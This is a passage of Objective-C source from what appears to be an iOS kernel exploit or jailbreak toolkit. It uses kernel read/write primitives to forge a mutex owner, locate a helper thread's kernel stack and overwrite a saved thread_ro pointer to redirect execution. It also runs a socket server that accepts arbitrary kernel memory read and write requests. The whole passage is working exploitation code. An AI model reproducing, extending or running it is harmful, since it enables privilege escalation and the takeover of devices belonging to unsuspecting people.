    RCIOWorkerTrace(@"plan=PASS seq=%u helper=0x%016llx dummy=0x%016llx target_tro=0x%016llx mutex=0x%016llx owner=0x%x",
        request->sequence, plan.helperThread, plan.dummyThread, plan.targetTro, plan.dummyMutex, plan.ownerCtid);
    int status = krw_kmax64(
        plan.dummyMutex, plan.ownerCtid);
    fprintf(stderr,
        "RC DUO WORKER_IO script_owner status=%d mutex=0x%016llx owner=0x%x\n",
        status, plan.dummyMutex, plan.ownerCtid);
    RCIOWorkerTrace(@"owner_store status=%d", status);
    ack.status = status;
    if (!RCIOTransfer(client, &ack, sizeof(ack), YES) ||
        status != KRWStatusOK) return NO;

    // The controller resumes the helper only after receiving the owner ACK,
    // then sends this fixed nonblocking start frame. Waiting for it removes
    // the old race where the worker sampled a zero kstack before the helper
    // had entered thread_set_exception_ports.
    if (!RCIOWorkerWaitCommandFrame(client, request->sequence,
                                    RCDuoWorkerCommandStart, 30000)) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_start=TIMEOUT seq=%u\n",
            request->sequence);
        int restoreStatus = krw_kwrite64_exact(plan.dummyMutex, 0);
        int drainStatus = krw_transport_quiesce(180000);
        fprintf(stderr,
            "RC DUO WORKER_IO script_start_recovery restore=%d drain=%d\n",
            restoreStatus, drainStatus);
        return NO;
    }

    RCIOWorkerTrace(@"start_frame=received");
    // All following kernel I/O is initiated here, with no controller request.
    usleep(100000);
    RCDuoTROResult result = {.phase = 1};
    uint64_t raw = 0, kstack = 0, savedSP = 0;
    uint64_t maskSlot = 0, retargetReadback = 0, mutexWord = 0;
    BOOL success = NO;
    BOOL readSessionOpen = NO;
    uint32_t failurePhase = 0;
    RCIOWorkerTrace(@"read_session_begin_attempt status=%d", 0);
    status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=stack begin=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto release_mutex;
    }
    readSessionOpen = YES;
    RCIOWorkerTrace(@"read_session_begin_ok");
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        result.phase = 2;
        if (RCIOWorkerRead64(plan.helperThread +
                o->thread_machine_kstackptr, &raw, "kstack")) {
            kstack = RCIOPointerForAccess(raw);
            if (RCIOIsKernelPointer(kstack) &&
                RCIOWorkerRead64(kstack + o->arm_kernel_saved_state_sp,
                    &savedSP, "saved-sp")) {
                result.kernelSP = RCIOPointerForAccess(savedSP);
                if (RCIOIsKernelPointer(result.kernelSP)) {
                    RCIOWorkerTrace(@"kstack_ok attempt=%u kstack=0x%016llx sp=0x%016llx",
                        attempt, kstack, result.kernelSP);
                    break;
                }
            }
        }
        RCIOWorkerTrace(@"kstack_read attempt=%u raw=0x%016llx kstack=0x%016llx savedSP=0x%016llx",
            attempt, raw, kstack, savedSP);
        fprintf(stderr,
            "RC DUO WORKER_IO script_wait_helper attempt=%u raw=0x%016llx\n",
            attempt, raw);
        usleep(50000);
    }
    if (!RCIOIsKernelPointer(result.kernelSP)) goto release_mutex;
    result.troSlot = result.kernelSP + kDuoWorkerTROStackSlot;
    maskSlot = result.kernelSP + kDuoWorkerTROMaskSlot;
    result.phase = 3;
    if (!RCIOWorkerRead64(result.troSlot, &result.savedTro,
                          "saved-tro") ||
        !RCIOWorkerRead64(maskSlot, &result.savedMask,
                          "saved-mask") ||
        result.savedTro != plan.dummyTro ||
        result.savedMask != plan.masks) {
        RCIOWorkerTrace(@"signature=FAIL tro=0x%016llx mask=0x%016llx exp_tro=0x%016llx exp_mask=0x%016llx",
            result.savedTro, result.savedMask, plan.dummyTro, plan.masks);
        fprintf(stderr,
            "RC DUO WORKER_IO script_signature=FAIL tro=0x%016llx mask=0x%016llx expected_tro=0x%016llx expected_mask=0x%016llx\n",
            result.savedTro, result.savedMask, plan.dummyTro, plan.masks);
        goto release_mutex;
    }
    RCIOWorkerTrace(@"signature=PASS sp=0x%016llx slot=0x%016llx", result.kernelSP, result.troSlot);
    fprintf(stderr,
        "RC DUO WORKER_IO script_signature=PASS sp=0x%016llx slot=0x%016llx\n",
        result.kernelSP, result.troSlot);
    status = krw_kread_bulk_session_end();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=stack end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto release_mutex;
    }
    result.phase = 4;
    result.flags |= RCDuoTROResultRetargetAttempted;
    RCIOWorkerTrace(@"retarget_begin slot=0x%016llx to=0x%016llx", result.troSlot, plan.targetTro);
    status = krw_kwrite64_exact(result.troSlot, plan.targetTro);
    fprintf(stderr,
        "RC DUO WORKER_IO script_retarget status=%d slot=0x%016llx\n",
        status, result.troSlot);
    if (status != KRWStatusOK) goto release_mutex;
    result.flags |= RCDuoTROResultRetargeted;

    /* The H18 exact carrier already waits its hardware completion window.
     * Starting a new bulk-read model solely to verify this blocked stack slot
     * has repeatedly wedged after the successful store on iPhone19,4.  The
     * helper cannot consume X27 while its mutex still has our live owner; move
     * directly to Cyanide's ownerless handoff.  If either exact store were not
     * to land, the later helper/guard proof fails closed without dispatching a
     * target PC. */
    RCIOWorkerTrace(@"handoff_begin mutex=0x%016llx", plan.dummyMutex);
    result.phase = 6;
    status = krw_kwrite64_exact(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx post_store_readback=skipped\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    RCIOWorkerTrace(@"quiesce_begin");
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    RCIOWorkerTrace(@"quiesce_end status=%d flags=0x%x", status, result.flags);
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);
    goto complete;

    /* Recovery path for a failed stack signature or retarget store. */
release_mutex:
    RCIOWorkerTrace(@"release_mutex phase=%u flags=0x%x", result.phase, result.flags);
    // A failed stack signature still leaves the helper asleep behind the
    // forged owner. Release that lock whenever its complete parked state is
    // observed, so the controller can wake and join the owned helper.
    if (!(result.flags & RCDuoTROResultRetargeted))
        failurePhase = result.phase;
    result.phase = 5;
    if (!readSessionOpen) {
        status = krw_kread_bulk_session_begin();
        if (status == KRWStatusOK) {
            readSessionOpen = YES;
        } else {
            fprintf(stderr,
                "RC DUO WORKER_IO script_read_session phase=mutex begin=%d error=%s\n",
                status, krw_last_error().UTF8String ?: "unknown");
            goto complete;
        }
    }
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        if (RCIOWorkerRead64(plan.dummyMutex, &mutexWord,
                             "parked-mutex")) {
            uint32_t state = (uint32_t)mutexWord;
            uint32_t owner = state & UINT32_C(0x0fffffff);
            uint32_t flags = state & UINT32_C(0xf0000000);
            uint32_t tails = (uint32_t)(mutexWord >> 32);
            if (owner == plan.ownerCtid &&
                flags == UINT32_C(0x40000000) && tails == 0) break;
        }
        fprintf(stderr,
            "RC DUO WORKER_IO script_mutex_wait attempt=%u value=0x%016llx\n",
            attempt, mutexWord);
        usleep(20000);
    }
    if (((uint32_t)mutexWord & UINT32_C(0x0fffffff)) != plan.ownerCtid ||
        ((uint32_t)mutexWord & UINT32_C(0xf0000000)) !=
            UINT32_C(0x40000000) || (mutexWord >> 32) != 0) goto complete;
    status = krw_kread_bulk_session_end();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=mutex end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    result.phase = 6;
    status = krw_kwrite64_exact(
        plan.dummyMutex, UINT64_C(0x0000000040000000));
    fprintf(stderr,
        "RC DUO WORKER_IO script_handoff status=%d mutex=0x%016llx\n",
        status, plan.dummyMutex);
    if (status != KRWStatusOK) goto complete;
    status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=handoff begin=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    readSessionOpen = YES;
    // The waiter may consume the ownerless handoff before this read. Both the
    // published ownerless word and the resulting unlocked zero are safe.
    if (!RCIOWorkerRead64(plan.dummyMutex, &result.mutexReadback,
                          "handoff-readback") ||
        (result.mutexReadback != UINT64_C(0x0000000040000000) &&
         result.mutexReadback != 0))
        goto complete;
    status = krw_kread_bulk_session_end();
    readSessionOpen = NO;
    if (status != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO script_read_session phase=handoff end=%d error=%s\n",
            status, krw_last_error().UTF8String ?: "unknown");
        goto complete;
    }
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    fprintf(stderr,
        "RC DUO WORKER_IO script_quiesce status=%d\n", status);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted |
                              RCDuoTROResultOwnerless |
                              RCDuoTROResultQuiesced)) ==
              (RCDuoTROResultRetargeted |
               RCDuoTROResultOwnerless |
               RCDuoTROResultQuiesced);

complete:;
    if (readSessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        readSessionOpen = NO;
        if (endStatus != KRWStatusOK) {
            fprintf(stderr,
                "RC DUO WORKER_IO script_read_session cleanup_end=%d error=%s\n",
                endStatus, krw_last_error().UTF8String ?: "unknown");
        }
    }
    if (!success && failurePhase) result.phase = failurePhase;
    int finalStatus = success ? KRWStatusOK : KRWStatusPrimitiveFailed;
    if (success && hasPostWake)
        result.flags |= RCDuoTROResultPostWakeArmed;
    RCIOWorkerTrace(@"complete status=%d phase=%u flags=0x%x sp=0x%016llx slot=0x%016llx",
        finalStatus, result.phase, result.flags, result.kernelSP, result.troSlot);
    fprintf(stderr,
        "RC DUO WORKER_IO script_result status=%d phase=%u flags=0x%x sp=0x%016llx slot=0x%016llx handoff=0x%016llx\n",
        finalStatus, result.phase, result.flags, result.kernelSP,
        result.troSlot, result.mutexReadback);
    BOOL published = RCIOWorkerSendResultFrame(
        client, request->sequence, finalStatus, &result,
        !success || !hasPostWake);
    if (!published || !success || !hasPostWake) return published;

    // The target exception action is not installed until the controller wakes
    // the parked helper. Wait for that verified helper return before issuing
    // AST_GUARD. The socket is kept nonblocking throughout this parked-helper
    // interval so a lost frame cannot strand either process in sbwait.
    if (!RCIOWorkerWaitCommandFrame(client, request->sequence,
                                    RCDuoWorkerCommandTrigger, 120000)) {
        result.phase = 9;
        result.flags &= ~RCDuoTROResultQuiesced;
        finalStatus = RCIOWorkerRestorePostWake(&plan.postWake, o);
        if (finalStatus == KRWStatusOK) {
            result.flags |= RCDuoTROResultRestored |
                RCDuoTROResultQuiesced;
        }
        RCIOWorkerSendResultFrame(
            client, request->sequence, KRWStatusPrimitiveFailed,
            &result, YES);
        return NO;
    }

    result.phase = 8;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = krw_kmax64(
        plan.postWake.triggerAddress, plan.postWake.triggerValue);
    fprintf(stderr,
        "RC DUO WORKER_IO post_wake_trigger address=0x%016llx value=0x%016llx status=%d\n",
        plan.postWake.triggerAddress, plan.postWake.triggerValue,
        finalStatus);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultTriggered;
        finalStatus = krw_transport_quiesce(180000);
        fprintf(stderr,
            "RC DUO WORKER_IO post_wake_trigger_quiesce status=%d\n",
            finalStatus);
        if (finalStatus == KRWStatusOK)
            result.flags |= RCDuoTROResultQuiesced;
    }
    published = RCIOWorkerSendResultFrame(
        client, request->sequence, finalStatus, &result, NO);
    if (!published) return NO;

    // Whether triggering succeeded or not, accept a restoration command so
    // the controller can unwind the three temporary target words.
    BOOL restoreCommand = RCIOWorkerWaitCommandFrame(
        client, request->sequence,
        RCDuoWorkerCommandRestore, 120000);
    result.phase = 9;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = RCIOWorkerRestorePostWake(&plan.postWake, o);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultRestored |
            RCDuoTROResultQuiesced;
    }
    published = RCIOWorkerSendResultFrame(
        client, request->sequence,
        restoreCommand ? finalStatus : KRWStatusPrimitiveFailed,
        &result, YES);
    return published && restoreCommand && finalStatus == KRWStatusOK;
}

typedef struct { uint8_t bytes[16]; } RCDuoTokenBox;
static void RCDuoWorkerIOServeConnectedClient(int client, RCDuoTokenBox tokenBox, KRWInfo info);

void RCDuoWorkerIOServer(void) {
    RCDuoTokenBox tokenBox = {{0}};
    if (!RCIOParseToken(tokenBox.bytes) ||
        !krw_duo_remotecall_milestone_is_supported() ||
        !krw_is_ready()) {
        fprintf(stderr, "RC DUO WORKER_IO server_identity_or_krw=FAIL\n");
        return;
    }
    KRWInfo info = krw_info();
    int listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener < 0) {
        fprintf(stderr, "RC DUO WORKER_IO socket_errno=%d\n", errno);
        return;
    }
    int reuse = 1;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    struct sockaddr_in address = RCIOAddress();
    if (bind(listener, (struct sockaddr *)&address, sizeof(address)) < 0 ||
        listen(listener, 1) < 0) {
        fprintf(stderr, "RC DUO WORKER_IO bind_errno=%d\n", errno);
        close(listener);
        return;
    }
    fd_set set;
    FD_ZERO(&set);
    FD_SET(listener, &set);
    struct timeval wait = {.tv_sec = 15};
    int selected = select(listener + 1, &set, NULL, NULL, &wait);
    if (selected != 1) {
        close(listener);
        return;
    }
    int client = accept(listener, NULL, NULL);
    close(listener);
    if (client < 0) return;
    RCDuoWorkerIOServeConnectedClient(client, tokenBox, info);
}

static void RCDuoWorkerIOServeConnectedClient(int client, RCDuoTokenBox tokenBox, KRWInfo info) {
    const uint8_t *token = tokenBox.bytes;
    RCIOSetSocketOptions(client);
    RCDuoWorkerHello hello = {0};
    BOOL helloRead = RCIOTransfer(client, &hello, sizeof(hello), NO);
    BOOL authenticated = helloRead &&
        hello.magic == kDuoWorkerIOMagic &&
        hello.slide == info.kernelSlide && hello.base == info.kernelBase &&
        memcmp(hello.token, token, sizeof(hello.token)) == 0;
    RCDuoWorkerHelloReply helloReply = {
        .magic = kDuoWorkerIOMagic,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
        .status = authenticated ? 0 : 1,
    };
    RCIOTransfer(client, &helloReply, sizeof(helloReply), YES);
    if (!authenticated) {
        fprintf(stderr, "RC DUO WORKER_IO auth=FAIL\n");
        close(client);
        return;
    }
    fprintf(stderr,
        "RC DUO WORKER_IO auth=PASS mode=socket-frame nonblocking=1\n");
    uint32_t expectedSequence = 1;
    BOOL usedCarrier = NO;
    BOOL terminalScript = NO;
    BOOL bulkSessionActive = NO;
    for (;;) {
        RCDuoWorkerRequest request = {0};
        if (!RCIOTransfer(client, &request, sizeof(request), NO)) break;
        RCDuoWorkerReply reply = {
            .magic = kDuoWorkerIOMagic,
            .sequence = expectedSequence,
            .status = KRWStatusInvalidArgument,
        };
        BOOL valid = request.magic == kDuoWorkerIOMagic &&
            request.sequence == expectedSequence &&
            request.reserved == 0;
        if (!valid) {
            fprintf(stderr,
                "RC DUO WORKER_IO request_invalid seq=%u expected=%u\n",
                request.sequence, expectedSequence);
            break;
        }
        ++expectedSequence;
        if (request.operation == RCDuoWorkerOpTROScript) {
            usedCarrier = YES;
            terminalScript = YES;
            fprintf(stderr,
                "RC DUO WORKER_IO script_request seq=%u state=received\n",
                request.sequence);
            BOOL published = RCIOWorkerTROScript(client, &request);
            fprintf(stderr,
                "RC DUO WORKER_IO script_terminal published=%d\n",
                published);
            if (!published) break;
            terminalScript = NO;
            continue;
        }
        if (request.operation == RCDuoWorkerOpWrite) {
            uint8_t bytes[kDuoWorkerMaxWrite];
            BOOL payloadValid = request.length > 0 &&
                request.length <= sizeof(bytes) && request.value == 0 &&
                RCIOTransfer(client, bytes, request.length, NO);
            if (payloadValid) {
                usedCarrier = YES;
                reply.status = krw_kwritebuf(request.address, bytes,
                                             request.length);
            }
            fprintf(stderr,
                "RC DUO WORKER_IO op=%u seq=%u address=0x%016llx length=%u status=%d error=%s\n",
                request.operation, request.sequence, request.address,
                request.length, reply.status,
                reply.status == KRWStatusOK ? "none" :
                    (krw_last_error().UTF8String ?: "unknown"));
            if (!RCIOTransfer(client, &reply, sizeof(reply), YES)) break;
            continue;
        }
        uint64_t start = (uint64_t)clock();
        switch ((RCDuoWorkerOp)request.operation) {
            case RCDuoWorkerOpRead:
                if (request.length > 0 &&
                    request.length <= sizeof(reply.data) &&
                    request.value == 0) {
                    usedCarrier = YES;
                    reply.status = krw_kreadbuf(request.address, reply.data,
                                                 request.length);
                    if (reply.status == KRWStatusOK)
                        reply.length = request.length;
                }
                break;
            case RCDuoWorkerOpWrite64:
                if (request.length == 0 && (request.address & 7) == 0) {
                    usedCarrier = YES;
                    reply.status = bulkSessionActive ?
                        krw_kwrite64_observed(request.address,
                                              request.value) :
                        krw_kwrite64_exact(request.address,
                                            request.value);
                }
                break;
            case RCDuoWorkerOpMax64:
                if (request.length == 0 && (request.address & 7) == 0) {
                    usedCarrier = YES;
                    reply.status = krw_kmax64(request.address,
                                              request.value);
                }
                break;
            case RCDuoWorkerOpQuiesce:
                if (!request.address && !request.value && !request.length)
                    reply.status = krw_transport_quiesce(180000);
                break;
            case RCDuoWorkerOpReadSessionBegin:
                if (!request.address && !request.value && !request.length) {
                    reply.status = krw_kread_bulk_session_begin();
                    if (reply.status == KRWStatusOK)
                        bulkSessionActive = YES;
                }
                break;
            case RCDuoWorkerOpReadSessionEnd:
                if (!request.address && !request.value && !request.length) {
                    reply.status = krw_kread_bulk_session_end();
                    if (reply.status == KRWStatusOK)
                        bulkSessionActive = NO;
                }
                break;
            case RCDuoWorkerOpClose:
                if (!request.address && !request.value && !request.length)
                    reply.status = KRWStatusOK;
                break;
            default:
                break;
        }
        fprintf(stderr,
            "RC DUO WORKER_IO op=%u seq=%u address=0x%016llx length=%u status=%d cpu_ticks=%llu error=%s\n",
            request.operation, request.sequence, request.address,
            request.length, reply.status,
            (unsigned long long)((uint64_t)clock() - start),
            reply.status == KRWStatusOK ? "none" :
                (krw_last_error().UTF8String ?: "unknown"));
        if (!RCIOTransfer(client, &reply, sizeof(reply), YES)) break;
        if (request.operation == RCDuoWorkerOpClose) break;
    }
    int sessionEnd = krw_kread_bulk_session_end();
    if (sessionEnd != KRWStatusOK) {
        fprintf(stderr,
            "RC DUO WORKER_IO final_read_session_end=%d error=%s\n",
            sessionEnd, krw_last_error().UTF8String ?: "unknown");
    }
    if (usedCarrier && !terminalScript) {
        int drain = krw_transport_quiesce(180000);
        fprintf(stderr, "RC DUO WORKER_IO final_quiesce=%d\n", drain);
    }
    close(client);
}

BOOL RCDuoWorkerIOStartSocketPair(RCDuoWorkerIO *io, NSError **error) {
    if (!io || !krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCIOError(4, @"exact Duo KRW is not ready");
        return NO;
    }
    RCDuoWorkerIOPrepareLocalToken();
    RCDuoTokenBox tokenBox = {{0}};
    if (!RCIOParseToken(tokenBox.bytes)) {
        if (error) *error = RCIOError(5, @"missing 128-bit worker token");
        return NO;
    }
    KRWInfo info = krw_info();
    if (!info.kernelSlide || !info.kernelBase) {
        if (error) *error = RCIOError(4, @"Duo KRW slide/base unavailable");
        return NO;
    }
    int pair[2] = {-1, -1};
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, pair) != 0) {
        if (error) *error = RCIOError(6, [NSString stringWithFormat:
            @"AF_UNIX socketpair failed: errno=%d", errno]);
        return NO;
    }
    int serverFD = pair[0];
    int clientFD = pair[1];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServeConnectedClient(serverFD, tokenBox, info);
    });
    RCIOSetSocketOptions(clientFD);
    *io = (RCDuoWorkerIO){
        .fd = -1,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
    };
    RCDuoWorkerHello hello = {
        .magic = kDuoWorkerIOMagic,
        .slide = info.kernelSlide,
        .base = info.kernelBase,
    };
    memcpy(hello.token, tokenBox.bytes, sizeof(hello.token));
    RCDuoWorkerHelloReply reply = {0};
    BOOL exchanged =
        RCIOTransfer(clientFD, &hello, sizeof(hello), YES) &&
        RCIOTransfer(clientFD, &reply, sizeof(reply), NO);
    if (!exchanged || reply.magic != kDuoWorkerIOMagic ||
        reply.status != 0 || reply.slide != info.kernelSlide ||
        reply.base != info.kernelBase) {
        close(clientFD);
        if (error) *error = RCIOError(7, @"Duo worker socketpair authentication failed");
        return NO;
    }
    io->fd = clientFD;
    return YES;
}

#pragma clang diagnostic pop
